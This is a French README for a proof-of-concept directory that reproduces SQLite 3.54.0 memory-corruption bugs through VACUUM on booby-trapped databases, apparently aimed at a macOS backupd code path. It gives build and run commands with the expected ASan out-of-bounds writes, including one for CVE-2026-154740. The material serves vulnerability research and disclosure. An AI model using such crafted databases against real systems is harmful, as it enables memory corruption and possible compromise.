# PoC — primitives SQLite via VACUUM (SQLite 3.54.0)

Tout est décrit dans [`../RAPPORT.md`](../RAPPORT.md). Rappel des prérequis :

```sh
# 1. Construire le CLI 3.54.0, le harnais ASan et le binaire non-ASan
#    (script du dépôt : tests/run_local_smuggling.sh ; sortie dans $OUT, ex. /tmp/sq)
#    $OUT contient : sqlite3_354, sim_asan, sim
# 2. Depuis ce dossier :
SQLITE354=/tmp/sq/sqlite3_354
$SQLITE354 < issue1_build.sql            # crée i1.db (idem issue2..issue6)
SQLITE354=$SQLITE354 python3 mkvac.py    # crée v1.db..v6.db (bases piégées)
ASAN_OPTIONS=detect_leaks=0 /tmp/sq/sim_asan run v1.db vo1.db   # attendu : ASan WRITE of size 4

# CVE-2026-154740 : bases déjà fournies (q7.db = base malformée, q7_vac.db = piégée)
ASAN_OPTIONS=detect_leaks=0 /tmp/sq/sim_asan run q7_vac.db q7_out.db
# attendu : ASan WRITE of size 272 dans fts5MergePrefixLists (sqlite3.c:258509)
```

Remarques :

- `sim` / `sim_asan` = `src/probe/vacuum_probe.c` compilé avec l'amalgame 3.54.0. Le mode `run`
  ouvre la base en `SQLITE_OPEN_READONLY` et exécute `VACUUM main INTO '<sortie>'`, comme
  `backupd` (`+[MBSQLiteFileHandle compactSQLiteDatabaseAtPath:toPath:error:]`).
- `sqlite3_asan` / `sqlite3_rec` / `sim_rec` (ASan simple, ASan « recover ») et `sqlite3_355_asan`
  ont été compilés pendant l'étude ; ils ne sont pas fournis ici (binaires). Voir §8 du rapport.
- Les fichiers `issueN_vacuum_trap.sql` contiennent le SQL appliqué à `iN.db` pour créer `vN.db`
  (vue `pwn` + ligne `sqlite_schema` falsifiée). `issueN_build.sql` et `issueN_trigger_fresh.sql`
  sont les étapes 1 et 2 des reproducteurs publics.
- `issue7_*` (R-Tree UAF, exige `UPDATE OR REPLACE`) et `issue8_*` (OOB read, exige `DROP TABLE`)
  ne passent pas par le chemin SELECT-only ; fournis pour référence.
- `q7_prefix_gen.py` régénère le SQL de construction de `q7.db` (CVE-2026-154740).
